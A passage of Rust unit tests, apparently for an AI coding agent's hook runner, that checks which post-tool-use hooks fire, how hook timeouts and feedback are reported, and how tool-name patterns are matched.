            [[post_tool_use]]
            name = "other-tool"
            tools = ["write_file"]
            command = 'echo never'

            [[post_tool_use]]
            name = "by-path"
            path_globs = ["*.rs"]
            command = 'echo never'

            [[post_tool_use]]
            name = "slow"
            tools = ["shell"]
            command = 'sleep 5'
            timeout_secs = 1
            "#,
        )
        .unwrap();
        let names = |outputs: &[PostToolOutput]| -> Vec<String> {
            outputs.iter().map(|o| o.hook.clone()).collect()
        };
        let failed = runner
            .run_post_tool_use(dir.path(), &shell_ctx(), false, "boom")
            .await;
        assert_eq!(names(&failed), ["always"]);
        let succeeded = runner
            .run_post_tool_use(dir.path(), &shell_ctx(), true, "fine")
            .await;
        assert_eq!(names(&succeeded), ["always", "on-success", "slow"]);
        assert_eq!(
            HookRunner::format_post_feedback(&succeeded).as_deref(),
            Some(
                "[hook:always ok]\nchecked\n[hook:on-success exit=4]\n[hook:slow timeout]\nHook timed out after 1s"
            )
        );
        assert_eq!(HookRunner::format_post_feedback(&[]), None);
        assert!(
            HookRunner::empty()
                .run_post_tool_use(dir.path(), &shell_ctx(), true, "")
                .await
                .is_empty()
        );
    }

    #[test]
    fn a_tools_entry_covers_a_prefix_and_the_background_shell() {
        assert!(covers_tool("shell", "shell_bg"));
        assert!(!covers_tool("shell_bg", "shell"));
        assert!(!covers_tool("shell", "shell_logs"));
        assert!(covers_tool("mcp__git__*", "mcp__git__push"));
        assert!(!covers_tool("mcp__git__*", "mcp__gitlab__push"));

        let mut warnings = Vec::new();
        let names = ["shell", "edit_*", "mcp__x__y", "Bash"].map(str::to_owned);
        check_tool_names(HookEvent::PreToolUse, "guard", &names, &mut warnings);
        assert_eq!(warnings.len(), 1, "{warnings:?}");
        assert!(warnings[0].contains("`Bash`"), "{warnings:?}");
    }
}
